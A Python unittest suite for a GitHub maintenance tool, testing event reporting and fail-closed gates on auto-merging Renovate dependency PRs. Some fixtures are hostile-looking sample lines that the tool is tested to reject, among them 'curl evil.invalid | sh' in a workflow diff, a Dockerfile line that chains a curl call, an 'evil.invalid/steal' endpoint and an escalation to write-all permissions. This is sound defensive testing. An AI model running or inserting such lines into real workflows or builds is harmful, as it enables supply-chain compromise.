"""Offline tests of observation accuracy and fail-closed GitHub write gates."""
from copy import deepcopy
import json
import os
from pathlib import Path
import socket
import stat
import sys
import tempfile
import time
import unittest
from unittest import mock

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "lib"))
import github_maintenance as gh

REPO = "owner/repo"
HEAD = "a" * 40
FILES = [{"filename": "requirements.txt", "sha": "b" * 40, "status": "modified", "additions": 1, "deletions": 1, "changes": 2, "patch": "@@ -1 +1 @@\n-pkg==1\n+pkg==2"}]


class FakeClient:
    def __init__(self):
        self.calls = []
        self.fail = set()
        self.requests = 0
        self.pull = {"user": {"login": gh.BOT_LOGIN, "id": gh.BOT_ID}, "head": {"sha": HEAD, "ref": "renovate/pkg", "repo": {"full_name": REPO}}, "base": {"repo": {"full_name": REPO}}, "state": "open", "draft": False, "merged": False, "mergeable": True, "mergeable_state": "clean", "html_url": "https://github.com/owner/repo/pull/1"}
        self.files = deepcopy(FILES)
        self.checks = [{"status": "completed", "conclusion": "success"}]
        self.contexts = []
        self.decision = "APPROVED"
        self.unresolved = False
        self.next_page = False
        self.branch_sha = HEAD
        self.branch_protected = False
        self.other_pulls = []
        self.issues = []
        self.runs = []
        self.followers = [{"login": "alice"}]
        self.repo = {"full_name": REPO, "archived": False, "private": True, "default_branch": "main", "forks_count": 0, "stargazers_count": 3}

    def request(self, endpoint, *, method="GET", body=None):
        self.calls.append((endpoint, method, body))
        self.requests += 1
        if endpoint in self.fail:
            raise gh.GitHubError("fixture failed")
        if endpoint == "user":
            return {"login": "owner"}
        if endpoint == "users/owner":
            return {"type": "User"}
        if endpoint.endswith("/actions/runs?per_page=100"):
            return {"workflow_runs": deepcopy(self.runs)}
        if endpoint.endswith("/pulls/1"):
            return deepcopy(self.pull)
        if endpoint == "repos/owner/repo":
            return self.repo
        if "/branches/" in endpoint:
            return {"protected": self.branch_protected, "commit": {"sha": self.branch_sha}}
        if endpoint.endswith("/status"):
            return {"statuses": self.contexts, "total_count": len(self.contexts), "state": "success" if all(x["state"] == "success" for x in self.contexts) else "failure"}
        if endpoint == "graphql":
            return {"data": {"repository": {"pullRequest": {"reviewDecision": self.decision, "reviewThreads": {"nodes": [{"isResolved": not self.unresolved}], "pageInfo": {"hasNextPage": self.next_page}}}}}}
        if endpoint.endswith("/reviews"):
            return {"id": 123, "state": "APPROVED", "commit_id": HEAD}
        if endpoint.endswith("/merge"):
            self.pull["merged"] = True
            self.pull["state"] = "closed"
            return {"merged": True}
        if "/issues/" in endpoint:
            return {"state": "closed", "title": "fixture", "html_url": "https://github.com/owner/repo/issues/1"}
        raise AssertionError(endpoint)

    def pages(self, endpoint, **kwargs):
        self.requests += 1
        if endpoint in self.fail:
            raise gh.GitHubError("fixture failed")
        if endpoint == "user/repos?affiliation=owner&visibility=all":
            return [self.repo]
        if endpoint.endswith("/issues?state=open"):
            return self.issues
        if endpoint.endswith("/pulls?state=open"):
            return []
        if "/pulls?state=open&head=" in endpoint:
            return self.other_pulls
        if endpoint.endswith("/followers"):
            return self.followers
        if endpoint.endswith("/code-scanning/alerts?state=open"):
            return []
        if endpoint.endswith("/files"):
            return self.files
        if "/check-runs?" in endpoint:
            return self.checks
        raise AssertionError(endpoint)

    def delete_branch_lease(self, repository, branch, sha):
        self.calls.append((repository + "/" + branch, "DELETE_LEASE", {"sha": sha}))
        if "delete_branch" in self.fail:
            raise gh.GitHubError("lost delete acknowledgement")


class GitHubMaintenanceTests(unittest.TestCase):
    def setUp(self):
        self.temp = tempfile.TemporaryDirectory()
        self.addCleanup(self.temp.cleanup)
        self.directory = Path(self.temp.name)
        self.client = FakeClient()
        self.config = {"owners": ["owner"], "follower_user": "owner", "code_scanning_repos": [REPO]}
        self.receipt = {"head_sha": HEAD, "files_sha256": gh.files_digest(FILES)}
        for method in ("connect", "connect_ex"):
            guard = mock.patch.object(socket.socket, method, side_effect=AssertionError("network forbidden"))
            guard.start()
            self.addCleanup(guard.stop)

    def run_task(self):
        return gh.run_maintenance(self.config, self.directory, client=self.client)

    def inspect(self):
        return gh.inspect_renovate(self.client, REPO, 1, self.receipt)

    def test_baseline_does_not_fabricate_new_stars_or_followers(self):
        result = self.run_task()
        self.assertEqual("succeeded", result["status"])
        self.assertTrue(result["baseline"])
        self.assertEqual([], result["events"])
        self.assertEqual(1, result["counts"]["repositories"])
        self.assertFalse([x for x in self.client.calls if x[1] != "GET"])

    def test_repeat_only_reports_actual_changes(self):
        self.assertFalse(self.run_task()["notify"])
        unchanged = self.run_task()
        self.assertEqual([], unchanged["events"])
        self.assertFalse(unchanged["notify"])
        self.client.repo["stargazers_count"] = 5
        self.client.followers.append({"login": "bob"})
        result = self.run_task()
        self.assertTrue(result["notify"])
        self.assertEqual({"stars_changed", "new_follower"}, {x["kind"] for x in result["events"]})
        self.assertEqual([], self.run_task()["events"])

    @staticmethod
    def workflow(identifier, status="completed", conclusion="success", workflow_id=1):
        return {"id": identifier, "workflow_id": workflow_id, "name": "CI " + str(identifier),
                "head_branch": "main", "head_sha": str(identifier).zfill(40),
                "status": status, "conclusion": conclusion, "run_attempt": 1,
                "html_url": "https://github.com/owner/repo/actions/runs/" + str(identifier)}

    def test_routine_workflow_changes_are_quiet_but_keep_full_local_evidence(self):
        self.client.runs = [self.workflow(1)]
        self.assertFalse(self.run_task()["notify"])
        states = [("completed", value) for value in ("success", "neutral", "cancelled", "skipped")]
        states += [(value, None) for value in ("queued", "in_progress", "waiting", "pending", "requested")]
        for identifier, (status, conclusion) in enumerate(states, 2):
            with self.subTest(status=status, conclusion=conclusion):
                self.client.runs = [self.workflow(identifier, status, conclusion)]
                report = self.run_task()
                self.assertFalse(report["notify"])
                self.assertEqual(len(report["events"]), 1)
                self.assertEqual(report["events"][0]["id"], identifier)
                self.assertEqual(report["counts"]["events"], 1)
                self.assertIn("1 changes;", report["summary"])
                self.assertNotIn(self.client.runs[0]["html_url"], report["notification_text"])
                saved = gh._load(self.directory / "report.json", {})
                self.assertEqual(saved["events"], report["events"])
                snapshot = gh._load(self.directory / "snapshot.json", {})
                self.assertEqual(snapshot["repositories"][REPO]["latest_runs"]["1:main"]["id"], identifier)

    def test_failed_unknown_and_inconsistent_workflow_changes_stay_visible(self):
        self.run_task()
        states = [("completed", value) for value in ("failure", "timed_out", "startup_failure", "action_required", None)]
        states += [("unknown", None), ("in_progress", "failure")]
        for identifier, (status, conclusion) in enumerate(states, 1):
            with self.subTest(status=status, conclusion=conclusion):
                self.client.runs = [self.workflow(identifier, status, conclusion)]
                report = self.run_task()
                self.assertTrue(report["notify"])
                self.assertIn(self.client.runs[0]["html_url"], report["notification_text"])

    def test_mixed_workflow_notice_excludes_success_without_losing_failure(self):
        self.run_task()
        self.client.runs = [self.workflow(1), self.workflow(2, conclusion="failure", workflow_id=2)]
        report = self.run_task()
        self.assertTrue(report["notify"])
        self.assertEqual(report["counts"]["events"], 2)
        self.assertIn("2 changes;", report["summary"])
        self.assertIn("1 relevant changes;", report["notification_text"])
        self.assertNotIn(self.client.runs[0]["html_url"], report["notification_text"])
        self.assertIn(self.client.runs[1]["html_url"], report["notification_text"])

    def test_social_and_issue_changes_survive_many_routine_workflow_changes(self):
        self.client.issues = [{"number": 1, "state": "open", "title": "fixture", "html_url": "https://github.com/owner/repo/issues/1"}]
        self.run_task()
        self.client.issues = []
        self.client.runs = [self.workflow(i, workflow_id=i) for i in range(1, 26)]
        self.client.repo["stargazers_count"] += 1
        self.client.followers.append({"login": "bob"})
        report = self.run_task()
        self.assertTrue(report["notify"])
        self.assertEqual(report["counts"]["events"], 28)
        self.assertIn('"after": "closed"', report["notification_text"])
        self.assertIn('"kind": "stars_changed"', report["notification_text"])
        self.assertIn('"kind": "new_follower"', report["notification_text"])
        self.assertNotIn('"kind": "workflow_changed"', report["notification_text"])

    def test_clean_baseline_is_quiet_but_actionable_and_unknown_baselines_notify(self):
        for label, run, pull, alert in [
            ("clean", self.workflow(1), None, None),
            ("failed", self.workflow(1, conclusion="failure"), None, None),
            ("unknown", self.workflow(1, status="unknown", conclusion=None), None, None),
            ("renovate", None, {**self.client.pull, "number": 1, "title": "Update dependency"}, None),
            ("scanning", None, None, {"number": 1, "rule": {"id": "rule"}, "html_url": "https://github.com/owner/repo/security/code-scanning/1"}),
        ]:
            with self.subTest(label=label), tempfile.TemporaryDirectory() as directory:
                client = FakeClient()
                client.runs = [run] if run else []
                original = client.pages
                def pages(endpoint, **kwargs):
                    if pull and endpoint.endswith("/pulls?state=open"):
                        return [pull]
                    if alert and endpoint.endswith("/code-scanning/alerts?state=open"):
                        return [alert]
                    return original(endpoint, **kwargs)
                client.pages = pages
                report = gh.run_maintenance(self.config, directory, client=client)
                self.assertTrue(report["baseline"])
                self.assertEqual(report["notify"], label != "clean")
                if label == "unknown":
                    self.assertIn("1 unclassified workflow states need review", report["notification_text"])
                    self.assertNotIn("unclassified", report["summary"])

    def test_nonworkflow_event_kinds_remain_visible(self):
        self.run_task()
        for kind in ("stars_changed", "forks_changed", "new_fork", "new_follower", "follower_removed",
                     "issue_changed", "pull_request_changed", "code_scanning_opened",
                     "code_scanning_no_longer_open", "future_event"):
            with self.subTest(kind=kind):
                event = {"kind": kind, "repository": REPO}
                with mock.patch.object(gh, "diff_snapshots", return_value=[event]):
                    report = self.run_task()
                self.assertTrue(report["notify"])
                self.assertEqual(report["events"], [event])
                self.assertIn('"kind": "' + kind + '"', report["notification_text"])

    def test_missing_followers_preserves_baseline(self):
        self.run_task()
        self.client.fail.add("users/owner/followers")
        result = self.run_task()
        self.assertEqual("retryable_failure", result["status"])
        self.assertTrue(result["replay_safe"])
        self.assertEqual([], result["events"])
        self.assertEqual(["alice"], gh._load(self.directory / "snapshot.json", {})["followers"])
        self.assertFalse(self.run_task()["notify"])
        self.client.fail.clear()
        self.assertTrue(self.run_task()["notify"])

    def test_repeated_inventory_error_notifies_only_once(self):
        self.client.fail.add("user")
        self.assertTrue(self.run_task()["notify"])
        self.assertFalse(self.run_task()["notify"])

    def test_old_observation_error_does_not_reappear_with_unrelated_social_change(self):
        from recurring_alerts import github_alert_text
        self.run_task()
        self.client.fail.add('users/owner/followers')
        first = self.run_task()
        self.assertTrue(first['notification_errors'])
        self.assertIn('https://github.com/owner?tab=repositories', github_alert_text({'result': first}))
        self.client.repo['stargazers_count'] += 1
        repeated = self.run_task()
        self.assertTrue(repeated['notify'])
        self.assertTrue(repeated['errors'])
        self.assertEqual(repeated['notification_errors'], [])
        self.assertIsNone(github_alert_text({'result': repeated}))

    def test_unknown_initial_workflow_has_a_concrete_review_link(self):
        from recurring_alerts import github_alert_text
        self.client.runs = [self.workflow(41, status='unknown', conclusion=None)]
        report = self.run_task()
        text = github_alert_text({'result': report})
        self.assertIn('unrecognized status', text)
        self.assertIn('https://github.com/owner/repo/actions/runs/41', text)

    def test_changed_existing_scan_emits_attention_without_url_only_noise(self):
        from recurring_alerts import github_alert_text
        row = {'number': 7, 'severity': 'low', 'rule': 'rule', 'message': 'finding',
               'location': {'path': 'a.py'}, 'url': 'old'}
        previous = {'code_scanning': {REPO: {'7': row}}}
        current = deepcopy(previous)
        current['code_scanning'][REPO]['7']['url'] = 'new'
        self.assertEqual(gh.diff_snapshots(previous, current), [])
        current['code_scanning'][REPO]['7']['severity'] = 'high'
        events = gh.diff_snapshots(previous, current)
        self.assertEqual([event['kind'] for event in events], ['code_scanning_changed'])
        self.assertIn('/owner/repo/security/code-scanning/7', github_alert_text({'result': {'events': events}}))

    def test_pending_dependency_ci_is_quiet_without_relaxing_merge_gates(self):
        from recurring_alerts import github_alert_text
        self.client.checks = [{'status': 'in_progress', 'conclusion': None}]
        pending = self.inspect()
        self.assertTrue(pending.get('ci_waiting_only'))
        self.assertFalse(pending['eligible_for_approval'])
        self.assertEqual(pending['blockers'], ['ci_not_all_success'])
        self.assertIsNone(github_alert_text({'result': {'notification_actions': [{**pending, 'state': 'blocked'}]}}))
        self.client.checks = [{'status': 'completed', 'conclusion': 'success'}]
        self.client.contexts = [{'state': 'failure'}]
        failed = self.inspect()
        self.assertFalse(failed.get('ci_waiting_only', False))
        self.assertFalse(failed['eligible_for_approval'])
        self.assertIn('/owner/repo/pull/1', github_alert_text({'result': {'notification_actions': [{**failed, 'state': 'blocked'}]}}))

    def test_issue_removed_from_open_listing_requires_confirmation(self):
        self.client.issues = [{"number": 1, "state": "open", "title": "fixture", "html_url": "https://github.com/owner/repo/issues/1"}]
        self.run_task()
        self.client.issues = []
        events = self.run_task()["events"]
        self.assertEqual("closed", events[0]["after"])
        self.assertTrue(any(x[0].endswith("/issues/1") for x in self.client.calls))

    def test_scope_change_cannot_reuse_baseline(self):
        self.run_task()
        self.config["code_scanning_repos"] = []
        with self.assertRaisesRegex(gh.MaintenanceError, "scope changed"):
            self.run_task()

    def test_snapshot_marks_current_observations_separately_from_retained_data(self):
        self.run_task()
        snapshot = gh._load(self.directory / "snapshot.json", {})
        self.assertEqual([REPO], snapshot["observed_repositories"])
        self.assertEqual([REPO], snapshot["observed_code_scanning"])
        self.client.fail.add("repos/owner/repo/issues?state=open")
        self.client.fail.add("repos/owner/repo/code-scanning/alerts?state=open")
        self.run_task()
        snapshot = gh._load(self.directory / "snapshot.json", {})
        self.assertIn(REPO, snapshot["repositories"])
        self.assertIn(REPO, snapshot["code_scanning"])
        self.assertEqual([], snapshot["observed_repositories"])
        self.assertEqual([], snapshot["observed_code_scanning"])

    def test_invalid_policies_rejected(self):
        for config in ({"owners": []}, {"owners": ["-bad"] , "max_requests": False}, {"owners": ["owner"], "repositories": ["outsider/repo"]}, {"owners": ["owner"], "follower_user": "other"}, {"owners": ["owner"], "unknown": True}, {"owners": ["owner"], "reviewed_prs": {"owner/repo#1": {"head_sha": HEAD}}}):
            with self.subTest(config=config), self.assertRaises(gh.MaintenanceError):
                gh.validate_config(config)

    def test_unavailable_allowlisted_repository_fails_closed(self):
        config = gh.validate_config({"owners": ["owner"], "repositories": ["owner/missing"]})
        with self.assertRaises(gh.GitHubError):
            gh.discover_repositories(self.client, config)

    def test_state_permissions_and_symlink_rejected(self):
        self.run_task()
        self.assertEqual(0o600, stat.S_IMODE((self.directory / "snapshot.json").stat().st_mode))
        (self.directory / "snapshot.json").unlink()
        target = self.directory / "target"
        target.write_text("{}")
        (self.directory / "snapshot.json").symlink_to(target)
        with self.assertRaises(OSError):
            self.run_task()

    def test_competing_observer_is_blocked(self):
        with gh._lock(self.directory):
            with self.assertRaisesRegex(gh.MaintenanceError, "already running"):
                self.run_task()

    def test_good_exact_review_is_eligible(self):
        self.assertTrue(self.inspect()["eligible_for_approval"])

    def test_display_name_and_renovate_branch_are_not_sufficient(self):
        self.client.pull["user"]["id"] += 1
        self.assertIn("unexpected_author", self.inspect()["blockers"])

    def test_non_renovate_branch_rejected(self):
        self.client.pull["head"]["ref"] = "codex/vendor"
        self.assertIn("not_renovate_branch", self.inspect()["blockers"])

    def test_cross_repo_pull_rejected(self):
        self.client.pull["head"]["repo"]["full_name"] = "other/repo"
        self.assertIn("cross_repository_pull", self.inspect()["blockers"])

    def test_missing_stale_or_changed_review_rejected(self):
        for receipt in (None, {"head_sha": "c" * 40, "files_sha256": self.receipt["files_sha256"]}, {"head_sha": HEAD, "files_sha256": "d" * 64}):
            self.assertIn("exact_host_review_required", gh.inspect_renovate(self.client, REPO, 1, receipt)["blockers"])

    def test_patch_truncation_and_binary_files_rejected(self):
        for mutation in ({"patch": None}, {"additions": 100}, {"deletions": 0}):
            files = deepcopy(FILES)
            files[0].update(mutation)
            with self.assertRaises(gh.MaintenanceError):
                gh.files_digest(files)

    def test_failed_skipped_pending_and_missing_ci_rejected(self):
        for checks in ([], [{"status": "queued"}], [{"status": "completed", "conclusion": "failure"}], [{"status": "completed", "conclusion": "skipped"}]):
            self.client.checks = checks
            self.assertFalse(self.inspect()["eligible_for_approval"])

    def test_failed_legacy_status_rejected_even_with_passing_checks(self):
        self.client.contexts = [{"state": "failure"}]
        self.assertIn("ci_not_all_success", self.inspect()["blockers"])

    def test_unresolved_and_truncated_review_threads_rejected(self):
        self.client.unresolved = True
        self.assertFalse(self.inspect()["eligible_for_approval"])
        self.client.unresolved, self.client.next_page = False, True
        self.assertFalse(self.inspect()["eligible_for_approval"])

    def test_changes_requested_rejected(self):
        self.client.decision = "CHANGES_REQUESTED"
        self.assertIn("changes_requested", self.inspect()["blockers"])

    def test_blocked_plan_does_not_write(self):
        result = gh.apply_renovate(self.client, self.directory, REPO, 1, None)
        self.assertEqual("blocked", result["state"])
        self.assertFalse(result["mutation_started"])
        self.assertFalse([x for x in self.client.calls if x[1] != "GET" and x[0] != "graphql"])

    def test_approval_and_merge_bind_exact_head_and_do_not_repeat(self):
        first = gh.apply_renovate(self.client, self.directory, REPO, 1, self.receipt)
        self.assertEqual("merged", first["state"])
        second = gh.apply_renovate(self.client, self.directory, REPO, 1, self.receipt)
        self.assertEqual("merged", second["state"])
        writes = [x for x in self.client.calls if x[0].endswith(("/reviews", "/merge"))]
        self.assertEqual(2, len(writes))
        self.assertEqual(HEAD, writes[0][2]["commit_id"])
        self.assertEqual(HEAD, writes[1][2]["sha"])

    def test_lost_approval_ack_cannot_replay(self):
        self.client.fail.add("repos/owner/repo/pulls/1/reviews")
        first = gh.apply_renovate(self.client, self.directory, REPO, 1, self.receipt)
        self.assertEqual("approval_uncertain", first["state"])
        self.client.fail.clear()
        second = gh.apply_renovate(self.client, self.directory, REPO, 1, self.receipt)
        self.assertEqual("approval_uncertain", second["state"])
        self.assertEqual(1, sum(x[0].endswith("/reviews") for x in self.client.calls))

    def test_lost_merge_ack_cannot_replay(self):
        self.client.fail.add("repos/owner/repo/pulls/1/merge")
        self.assertEqual("merge_uncertain", gh.apply_renovate(self.client, self.directory, REPO, 1, self.receipt)["state"])
        self.client.fail.clear()
        self.assertEqual("merge_uncertain", gh.apply_renovate(self.client, self.directory, REPO, 1, self.receipt)["state"])
        self.assertEqual(1, sum(x[0].endswith("/merge") for x in self.client.calls))

    def test_approved_waiting_gate_resumes_without_approval_replay(self):
        self.client.pull["mergeable_state"] = "blocked"
        self.assertEqual("approved_waiting_gates", gh.apply_renovate(self.client, self.directory, REPO, 1, self.receipt)["state"])
        self.client.pull["mergeable_state"] = "clean"
        self.assertEqual("merged", gh.apply_renovate(self.client, self.directory, REPO, 1, self.receipt)["state"])
        self.assertEqual(1, sum(x[0].endswith("/reviews") for x in self.client.calls))

    def test_request_budget_and_deadline_prevent_subprocess(self):
        for client in (gh.GitHubClient(deadline=time.time() - 1), gh.GitHubClient(max_requests=0)):
            with mock.patch.object(gh.subprocess, "Popen", side_effect=AssertionError("spawn forbidden")):
                with self.assertRaises(gh.GitHubError):
                    client.request("user")

    def test_pagination_has_explicit_cap(self):
        client = gh.GitHubClient()
        with mock.patch.object(client, "request", return_value=[{}] * 100) as request:
            with self.assertRaisesRegex(gh.GitHubError, "pagination limit"):
                client.pages("user/repos", max_pages=2)
            self.assertEqual(2, request.call_count)

    def test_external_api_endpoint_is_rejected(self):
        with self.assertRaises(gh.GitHubError):
            gh.GitHubClient().request("https://evil.invalid/steal")

    def pin_change(self, path, old, new):
        return [{"filename": path, "sha": "b" * 40, "status": "modified", "additions": 1, "deletions": 1, "changes": 2, "patch": "@@ -1 +1 @@\n-" + old + "\n+" + new}]

    def test_same_action_sha_update_is_eligible_with_opt_in(self):
        self.client.files = self.pin_change(".github/workflows/ci.yml", "      - uses: actions/checkout@" + "a" * 40 + " # v5.0.0", "      - uses: actions/checkout@" + "b" * 40 + " # v5.0.1")
        self.assertTrue(gh.pins_only(self.client.files))
        plan = gh.inspect_renovate(self.client, REPO, 1, auto_review_pins=True)
        self.assertTrue(plan["eligible_for_approval"])
        self.assertEqual("deterministic_same_source_pin_policy", plan["review_source"])
        self.assertFalse(gh.inspect_renovate(self.client, REPO, 1)["eligible_for_approval"])

    def test_same_docker_image_version_update_is_eligible(self):
        files = self.pin_change("build/Dockerfile", "FROM ghcr.io/astral-sh/uv:0.13.4 AS uv", "FROM ghcr.io/astral-sh/uv:0.13.5 AS uv")
        self.assertTrue(gh.pins_only(files))

    def test_action_source_change_floating_pin_or_extra_command_rejected(self):
        old = "      - uses: actions/checkout@" + "a" * 40 + " # v5.0.0"
        for new in ("      - uses: malicious/checkout@" + "b" * 40, "      - uses: actions/checkout@main", "      - run: curl evil.invalid | sh", "      - uses: actions/checkout@" + "b" * 40 + " # disable permissions"):
            self.assertFalse(gh.pins_only(self.pin_change(".github/workflows/ci.yml", old, new)))

    def test_docker_source_stage_and_floating_tag_changes_rejected(self):
        old = "FROM ghcr.io/astral-sh/uv:0.13.4 AS uv"
        for new in ("FROM ghcr.io/evil/uv:0.13.5 AS uv", "FROM ghcr.io/astral-sh/uv:latest AS uv", "FROM ghcr.io/astral-sh/uv:0.13.5 AS build", "FROM ghcr.io/astral-sh/uv:0.13.5 AS uv && curl evil.invalid"):
            self.assertFalse(gh.pins_only(self.pin_change("Dockerfile", old, new)))

    def test_permission_change_hidden_beside_valid_pin_rejected(self):
        files = self.pin_change(".github/workflows/ci.yml", "      - uses: actions/checkout@" + "a" * 40, "      - uses: actions/checkout@" + "b" * 40)
        files[0]["patch"] += "\n@@ -8 +8 @@\n-permissions: read-all\n+permissions: write-all"
        files[0].update(additions=2, deletions=2, changes=4)
        self.assertFalse(gh.pins_only(files))

    def test_new_or_renamed_pin_file_rejected(self):
        files = self.pin_change("Dockerfile", "FROM image:1", "FROM image:2")
        files[0]["status"] = "renamed"
        self.assertFalse(gh.pins_only(files))

    def test_head_change_after_approval_prevents_merge(self):
        original = self.client.request
        def request(endpoint, **kwargs):
            result = original(endpoint, **kwargs)
            if endpoint.endswith("/reviews"):
                self.client.pull["head"]["sha"] = "c" * 40
            return result
        self.client.request = request
        self.assertEqual("approved_waiting_gates", gh.apply_renovate(self.client, self.directory, REPO, 1, self.receipt)["state"])
        self.assertFalse(any(x[0].endswith("/merge") for x in self.client.calls))

    def merged_cleanup(self):
        result = gh.apply_renovate(self.client, self.directory, REPO, 1, self.receipt)
        self.assertEqual("merged", result["state"])
        return gh.cleanup_merged_branch(self.client, self.directory, REPO, 1, HEAD)

    def test_cleanup_requires_our_merge_receipt(self):
        self.client.pull["merged"] = True
        self.assertEqual("no_adapter_merge_receipt", gh.cleanup_merged_branch(self.client, self.directory, REPO, 1, HEAD)["reason"])

    def test_cleanup_passes_exact_sha_lease_and_does_not_repeat(self):
        self.assertEqual("deleted", self.merged_cleanup()["state"])
        self.assertEqual("deleted", gh.cleanup_merged_branch(self.client, self.directory, REPO, 1, HEAD)["state"])
        deletes = [x for x in self.client.calls if x[1] == "DELETE_LEASE"]
        self.assertEqual(1, len(deletes))
        self.assertEqual(HEAD, deletes[0][2]["sha"])

    def test_cleanup_moved_protected_or_default_branch_is_blocked(self):
        for reason in ("moved", "protected", "default"):
            with self.subTest(reason=reason):
                self.client = FakeClient()
                if reason == "moved": self.client.branch_sha = "c" * 40
                if reason == "protected": self.client.branch_protected = True
                if reason == "default": self.client.repo["default_branch"] = "renovate/pkg"
                gh._save(self.directory / "actions.json", {})
                self.assertEqual("cleanup_blocked", self.merged_cleanup()["state"])
                self.assertFalse(any(x[1] == "DELETE_LEASE" for x in self.client.calls))

    def test_cleanup_other_open_pr_blocks_deletion(self):
        self.client.other_pulls = [{"number": 2}]
        self.assertEqual("other_open_pull_request", self.merged_cleanup()["reason"])
        self.assertFalse(any(x[1] == "DELETE_LEASE" for x in self.client.calls))

    def test_cleanup_uncertain_delete_never_replays(self):
        self.client.fail.add("delete_branch")
        self.assertEqual("cleanup_uncertain", self.merged_cleanup()["state"])
        self.client.fail.clear()
        self.assertEqual("cleanup_uncertain", gh.cleanup_merged_branch(self.client, self.directory, REPO, 1, HEAD)["state"])
        self.assertEqual(1, sum(x[1] == "DELETE_LEASE" for x in self.client.calls))

    def test_cleanup_already_absent_is_not_error(self):
        original = self.client.request
        def request(endpoint, **kwargs):
            if "/branches/" in endpoint:
                raise gh.GitHubError("not found", status=404)
            return original(endpoint, **kwargs)
        self.client.request = request
        self.assertEqual("already_absent", self.merged_cleanup()["state"])


if __name__ == "__main__":
    unittest.main()
